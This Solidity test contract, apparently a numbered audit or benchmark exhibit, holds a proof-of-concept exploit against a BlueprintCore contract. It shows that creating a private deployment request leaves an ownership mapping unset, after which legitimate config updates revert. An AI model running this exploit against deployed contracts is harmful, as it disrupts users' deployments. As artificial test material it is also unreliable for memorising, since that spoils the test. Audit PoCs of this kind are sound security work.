// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address creator = address(0xBEEF);
        _victim(creator);
        _attacker(creator);
        _protocol(address(blueprint));

        // Normal admin setup: enable mockToken as a payment token (cost defaults to 0)
        blueprint.addPaymentAddress(address(mockToken));

        _beforeProbe(creator);
        _attack(creator);
        _afterProbe(creator);
    }

    // Legitimate update on a request created via createAgentWithToken (deploymentOwners IS set)
    function _beforeProbe(address creator) private {
        bytes32 pid = keccak256("p1");
        vm.prank(creator);
        bytes32 req = blueprint.createAgentWithToken(
            pid, "prop1", address(0xCAFE), "url1", address(mockToken)
        );
        vm.prank(creator);
        bool ok = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.updateWorkerDeploymentConfig,
                (address(mockToken), pid, req, "cfg1")
            )
        );
        assertTrue(ok, "before probe failed");
    }

    // Attacker (the creator) creates a private deployment request, which leaves
    // deploymentOwners[requestID] unset.
    function _attack(address creator) private {
        bytes32 pid = keccak256("p2");
        vm.prank(creator);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "prop2", address(0xCAFE), "url2"
        );
    }

    // Fresh legitimate update on the private request must now revert
    function _afterProbe(address creator) private {
        bytes32 pid = keccak256("p2");
        bytes32 req = blueprint.getLatestDeploymentRequestID(creator);
        vm.prank(creator);
        bool ok = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.updateWorkerDeploymentConfig,
                (address(mockToken), pid, req, "cfg2")
            )
        );
        assertFalse(ok, "after probe should fail");
    }
}
